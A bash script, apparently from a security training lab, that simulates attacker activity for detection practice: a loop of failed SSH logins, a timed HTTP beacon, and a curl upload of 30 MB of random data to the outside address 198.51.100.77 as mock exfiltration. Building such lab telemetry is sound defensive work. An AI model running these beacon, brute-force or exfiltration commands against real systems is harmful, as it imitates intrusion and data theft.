#!/usr/bin/env bash
# Generate the lab activity (run on the host named in the first argument; lab VMs only).
#   cl02-bruteforce : 12 SSH attempts with a non-existent user against CL01 (no passwords involved)
#   cl02-beacon     : cleartext HTTP beacon every 60 s for 8 minutes
#   cl01-exfil      : stage 30 MB of random data and upload it over HTTPS to 198.51.100.77
set -euo pipefail
case "${1:-}" in
  cl02-bruteforce)
    for i in $(seq 1 12); do
      ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=3 "labscan${i}@10.0.10.23" true 2>/dev/null || true
      sleep 2
    done ;;
  cl02-beacon)
    for _ in $(seq 1 8); do
      curl -s -o /dev/null "http://198.51.100.77/sync/check-in?id=$(hostname)" || true
      sleep 60
    done ;;
  cl01-exfil)
    head -c 30M /dev/urandom > /tmp/lab-blob.bin
    curl -sk --data-binary @/tmp/lab-blob.bin https://198.51.100.77/upload
    rm -f /tmp/lab-blob.bin ;;
  *) echo "usage: $0 cl02-bruteforce|cl02-beacon|cl01-exfil" >&2; exit 2 ;;
esac
